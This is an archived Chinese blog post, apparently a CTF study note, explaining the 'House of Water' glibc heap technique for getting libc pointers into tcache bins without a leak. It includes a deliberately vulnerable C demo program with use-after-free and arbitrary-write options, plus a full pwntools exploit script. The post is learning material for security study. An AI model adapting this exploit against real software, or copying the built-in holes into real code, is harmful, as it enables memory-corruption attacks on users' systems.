---
title: hosue of water
author: zer00ne
blog_name: Hexo
blog_url: https://khighl.github.io/
source_url: https://khighl.github.io/2025/08/02/hosue%20of%20water
published_at: '2025-08-01'
archived_at: '2027-01-01'
category: 03-binary-reverse
tags: []
summary: 'house of water : 一种无泄露情况下的堆利用手法| 0 | 前言一种可以在没有显式打印函数存在情况下,将libc指针写入tcachebins的手法 虽然条件苛刻但是思路十分巧妙 | 1 | 利用条件 我们可以对堆块进行use-after-free操作
  能够malloc/free一个较大堆块(0x9000)...'
license: 版权归原作者所有
content_hash: sha256:aa8ead7226654ce891f7388dd70c84e7502477a3ca7931895b845986d586a5a0
---

> **原文标题**：hosue of water
> **作者 / 博客**：zer00ne（[Hexo](https://khighl.github.io/)）
> **原文链接**：<https://khighl.github.io/2025/08/02/hosue%20of%20water>
> **发布日期**：2025-08-01 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# house of water : 一种无泄露情况下的堆利用手法

## | 0 | 前言

一种可以在没有显式打印函数存在情况下,将libc指针写入tcachebins的手法

虽然条件苛刻但是思路十分巧妙

## | 1 | 利用条件

- 我们可以对堆块进行use-after-free操作
- 能够malloc/free一个较大堆块(0x9000)

无需溢出与泄露内存即可完成攻击

我们在攻击的过程中需要几枚悬空指针,如果在真实ctf环境中要先堆好风水,预留好指针的位置

## | 2 | 攻击演示

### 0x00设置伪造chunksize

当我们申请了0x3d0与0x3e0两种堆块并释放后,在tcachebins_struct中会出现一个0x10001

```python
add(0,0x3d8)
add(1,0x3e8)
free(0)
free(1)
```

如下

![1754117890599](./images/01.webp)

这个可以作为我们伪造的size,让ptmalloc误认为这里存在一个大小为0x10000,已被申请的堆块

假如这个大堆块伪造成功,这个堆块的内容便与tcachebins_struct中的指针数组重叠(0x20,0x30的指针)

如将libc写入,我们就可以从tcachebins中���请libc地址

![1754118357725](./images/02.webp)

### 0x01填充big_chunk

```python
for i in range(7):
    add(2+i,0x88)
#=============================================usort_start
add(9,0x88)
add(10,0x18)
#=============================================usort_middle
add(11,0x88)
add(12,0x18)
#=============================================usort_end
add(13,0x88)
add(14,0x18)
#=============================================
add(15,0xf000)
add(16,0x18)
edit(16,p64(0x10000)+p64(0x20))
```

七个堆块不仅要用来填充0x10000的伪造chunk,还需要堵住tcachebins中0x90的位置,让其他释放的0x90堆块不进入tcachebins

剩下的三个0x88的堆块在后续中的作用关键,它们需要进入unsort_bins中,所以使用0x20的堆块将它们隔开

最后使用0xf000不满0x10000的堆块,并在最后申请的小堆块中伪造pre_size与size

此时big_chunk的前(pre_inuse:0x10001)后(presize:0x10000)都设置好了

### 0x02填充tcachebins

```python
for i in range(7):
    free(2+i)
```

前面说的,将tcachebins中的0x90部分填满7

### 0x03伪造big_chunk的fd,bk

我将chunk[9,11,13]分别命名为usort_start,usort_middle与usort_end

```python
usort_start=0x000055555555be60
usort_end=0x000055555555bfc0
write(usort_start-0x18,p64(0x31))
Free(usort_start-0x10)
write(usort_start-0x8,p64(0x91))
#=============================================
write(usort_end-0x18,p64(0x21))
Free(usort_end-0x10)
write(usort_end-0x8,p64(0x91))
```

如果我们想将libc指针写入bigchunk,我们就要利用unsortedbins中堆块被申请后脱钩时不会清空fd,bk指针的操作

而我们不能直接free掉big_chunk(会产生double free or corruption (!prev))

我们就想能不能通过末尾覆盖fd/bk,将一个合法的unsortedbins修改为big_chunk

此时我们通过以上free操作,将usort_start-0x8与usort_end-0x8写入了teachebins的0x20/0x30指针处,也就是 big_chunk 的fd/bk处

![1754120125382](./images/03.webp)

图中白框处同时是big_chunk的fd/bk

### 0x04伪造unsortedbins的fd/bk

```python
free(13)
free(11)#为big_chunk占位
free(9)
write(usort_start,p64(0x55555555b000+0x80))
write(usort_end+8,p64(0x55555555b000+0x80))
```

现在我们只需要再将usort_start与usort_end放入unsortedbins并修改着两个堆块的fd/bk指针为heap_base+0x80就可以手动形成一个unsortbins链

在未修改前,unsortedbins的结构

```python
unsortedbin
all: 0x55555555be50 —▸ 0x55555555bf00 —▸ 0x55555555bfb0 —▸ 0x7ffff7e1ace0 (main_arena+96) ◂— 0x55555555be50
```

其中0x55555555be50为usort_start,0x55555555bfb0为usort_end

通过uaf部分写usort_start.fd与usort_end.bk,会将unsortedbins的结构修改为(只差了三个字节,所以还得爆破4bits)

```python
unsortedbin
all: 0x55555555be50 —▸ 0x55555555b080 —▸ 0x55555555bfb0 —▸ 0x7ffff7e1ace0 (main_arena+96) ◂— 0x55555555be50
```

可以看到0x55555555b080(big_chunk)已经成功取代0x55555555bf00(usort_middle)

![1754121027548](./images/04.webp)

### 0x05将libc印在teachebins

如果此时我们如果申请一个大于0x90的堆块,ptmalloc就会从big_chunk中取出堆块,并在脱钩时将libc写入申请的chunk的fd/bk位

```python
add(20,0x388)
```

![1754121514663](./images/05.webp)

成功在未泄露的情况下申请到libc指针

在glibc源码中

> ✅ malloc 为了防止“被重用的 freed chunk”再次参与链表，防御 unsorted bin attack，这里会手动清除 fd/bk。

glibc 的开发者用一种”自指向 main_arena 的方式”来标识:这个 chunk 已经被取出,不应该再进 bin。

## | 3 | 总POC

```c
#include
#include
#include

#define N 1000

char* note[N];
int size[N];
void init()
{
    setbuf(stdin, 0);
    setbuf(stdout, 0);
    setbuf(stderr, 0);
}

void menu()
{
    puts("1.add");
    puts("2.delet");
    puts("3.edit");
    puts("4.show");
}

void add()
{
    int sz,idx;
    puts("idx:");
    scanf("%d",&idx);
    puts("size:");
    scanf("%d",&sz);
    note[idx]=(char *)malloc(sz);
    size[idx]=sz;
}

void delet()
{
    int idx;
    puts("idx:");
    scanf("%d",&idx);
    free(note[idx]);
}

void edit()
{
    int idx,sz;
    puts("idx:");
    scanf("%d",&idx);
    puts(">>");
    read(0,note[idx],size[idx]);
}

void show()
{
    int idx;
    puts("idx:");
    scanf("%d",&idx);
    printf(">>: %s",note[idx]);
}
void key_free()
{
    char* p[1];
    puts(">> ");
    read(0,p,0x8);
    free((char*)p[0]);
}

void write_in()
{
    char* p[1];
    int sz;
    puts(">> ");
    read(0,p,0x8);
    puts(">> ");
    scanf("%d",&sz);
    puts(">> ");
    read(0,(char*)p[0],sz);
}

int main()
{
    int x;
    init();
    puts("the uaf demo");
    while(1){
        menu();
        puts(">> ");
        scanf("%d",&x);
        if(x==1){
           add();
        }
        else if(x==2){
           delet();
        }
        else if(x==3){
           edit();
        }
        else if(x==4){
           show();
        }
        else if (x==6){
           key_free();
        }
        else if (x==7){
           write_in();
        }
        else{
            return 0;
        }
    }
}
```

```python
from pwn import *
io=process('./pwn')
libc=ELF('./libc.so.6')
#context.log_level='debug'
def bug():
    gdb.attach(io)
def ch(Id):
    io.sendlineafter(b">> \n",str(Id).encode())
def add(Id,size):
    ch(1)
    io.sendlineafter(b"idx:\n",str(Id).encode())
    io.sendlineafter(b"size:\n",str(size).encode())
    print(f"[+]add a {hex(size)} chunk at {Id}")
def free(Id):
    ch(2)
    io.sendlineafter(b"idx:\n",str(Id).encode())
    print(f"[+]free the {Id} chunk")
def edit(Id,payload):
    ch(3)
    io.sendlineafter(b"idx:\n",str(Id).encode())
    io.sendafter(b">>\n",payload)
    print(f"[+]have edit the {Id} chunk")
def Free(addr):
    ch(6)
    io.sendafter(b">> ",p64(addr))
def write(addr,payload):
    ch(7)
    io.sendafter(b">> ",p64(addr))
    io.sendlineafter(b">> ",str(len(payload)).encode())
    io.sendafter(b">> ",payload)
#=============================================set fake size
add(0,0x3d8)
add(1,0x3e8)
free(0)
free(1)
#=============================================set padding
for i in range(7):
    add(2+i,0x88)
#=============================================usort_start
add(9,0x88)
add(10,0x18)
#=============================================
add(11,0x88)
add(12,0x18)
#=============================================usort_end
add(13,0x88)
add(14,0x18)
#=============================================
add(15,0xf000)
add(16,0x18)
edit(16,p64(0x10000)+p64(0x20))
for i in range(7):
    free(2+i)
usort_start=0x000055555555be60
usort_end=0x000055555555bfc0
write(usort_start-0x18,p64(0x31))
Free(usort_start-0x10)
write(usort_start-0x8,p64(0x91))
#=============================================
write(usort_end-0x18,p64(0x21))
Free(usort_end-0x10)
write(usort_end-0x8,p64(0x91))
#=============================================
free(13)
free(11)
free(9)
#bug()
write(usort_start,p64(0x55555555b000+0x80))
write(usort_end+8,p64(0x55555555b000+0x80))
#=============================================
add(20,0x388)
#bug()
#=============================================house of water end
io.interactive()
```
